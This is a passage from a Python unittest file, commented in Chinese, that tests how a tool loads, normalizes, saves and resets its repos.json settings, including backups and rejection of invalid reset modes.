                self.assertEqual(handler._json.call_args[0][0]["scan_scope"], "all")
                data = json.loads(path.read_text(encoding="utf-8"))
                self.assertEqual(data["settings"]["scan_scope"], "all")
                self.assertEqual(data["settings"]["keep_zips"], 2)  # 其他设置不动
                self.assertIn("sample", data["repos"])             # 仓库注册不动

                handler._json.reset_mock()
                handler._read_json = mock.Mock(return_value={"scan_scope": "install_set"})
                handler.do_POST()
                self.assertEqual(handler._json.call_args[0][1], 400)
                self.assertEqual(
                    json.loads(path.read_text(encoding="utf-8"))["settings"]["scan_scope"], "all")

                # 空 body：只回报当前值，不产生一次无意义的落盘
                handler._json.reset_mock()
                handler._read_json = mock.Mock(return_value={})
                with mock.patch.object(tm, "save_config") as save:
                    handler.do_POST()
                save.assert_not_called()
                self.assertEqual(handler._json.call_args[0][0]["scan_scope"], "all")

    def test_load_config_normalizes_settings_and_keeps_repos(self):
        # settings 缺失/不是对象/scan_scope 非法 → 回落到默认值，仓库注册原样保留
        for bad in (None, [], "all", {"scan_scope": "install_set"}, {"scan_scope": 1}):
            with self.subTest(settings=bad), tempfile.TemporaryDirectory() as tmp:
                path = Path(tmp) / "repos.json"
                payload = {"repos": {"sample": {"id": "sample"}}}
                if bad is not None:
                    payload["settings"] = bad
                path.write_text(json.dumps(payload), encoding="utf-8")
                with mock.patch.object(tm, "CONFIG_PATH", path):
                    data = tm.load_config()
                self.assertEqual(data["settings"], dict(tm.DEFAULT_SETTINGS))
                self.assertEqual(list(data["repos"]), ["sample"])

    def test_load_config_rejects_non_object_root(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "repos.json"
            path.write_text("[]", encoding="utf-8")
            with mock.patch.object(tm, "CONFIG_PATH", path):
                with self.assertRaises(RuntimeError) as ctx:
                    tm.load_config()
            self.assertIn(path.name, str(ctx.exception))

    def test_reset_config_backs_up_and_can_keep_repos(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "repos.json"
            path.write_text(json.dumps({"settings": {"keep_zips": 9, "scan_scope": "all",
                                                     "lang": "zh-CN"},
                                        "repos": {"sample": {"id": "sample"}}}),
                            encoding="utf-8")
            with mock.patch.object(tm, "CONFIG_PATH", path):
                result = tm.reset_config("settings")
            self.assertEqual(result["mode"], "settings")
            self.assertTrue(result["repos_kept"])
            backup = Path(result["backup"])
            self.assertTrue(backup.is_file())
            self.assertEqual(json.loads(backup.read_text(encoding="utf-8"))["settings"]["keep_zips"], 9)
            after = json.loads(path.read_text(encoding="utf-8"))
            # 语言是界面偏好：重置安装/安全设置时保留，否则下次启动会回落到系统语言
            self.assertEqual(after["settings"], dict(tm.DEFAULT_SETTINGS, lang="zh-CN"))
            self.assertIn("sample", after["repos"])  # 仓库注册保留

    def test_reset_config_falls_back_to_full_when_unparsable(self):
        # 手工改坏的 repos.json：settings 模式无法保留注册，退化为整份默认，但原件照样备份
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "repos.json"
            path.write_text('{"settings": {"keep_zips": 2}, "repos": {', encoding="utf-8")
            with mock.patch.object(tm, "CONFIG_PATH", path):
                result = tm.reset_config("settings")
            self.assertEqual(result["mode"], "full")
            self.assertFalse(result["repos_kept"])
            self.assertTrue(Path(result["backup"]).is_file())
            self.assertEqual(json.loads(path.read_text(encoding="utf-8")),
                             {"settings": dict(tm.DEFAULT_SETTINGS), "repos": {}})

    def test_reset_config_api_validates_mode_and_returns_result(self):
        handler = tm.UiHandler.__new__(tm.UiHandler)
        handler.path = "/api/config/reset"
        handler._guard_mutation = mock.Mock(return_value=True)
        handler._read_json = mock.Mock(return_value={"mode": "full"})
        handler._json = mock.Mock()
        with mock.patch.object(tm, "reset_config",
                               return_value={"ok": True, "mode": "full",
                                             "backup": "", "repos_kept": False}) as reset:
            handler.do_POST()
            reset.assert_called_once_with("full")
        self.assertTrue(handler._json.call_args[0][0]["ok"])
        for mode in ("everything", "", 1, None):
            handler._json.reset_mock()
            handler._read_json = mock.Mock(return_value={"mode": mode})
            with mock.patch.object(tm, "reset_config") as reset:
                handler.do_POST()
                reset.assert_not_called()
            self.assertEqual(handler._json.call_args[0][1], 400)


if __name__ == "__main__":
    unittest.main()
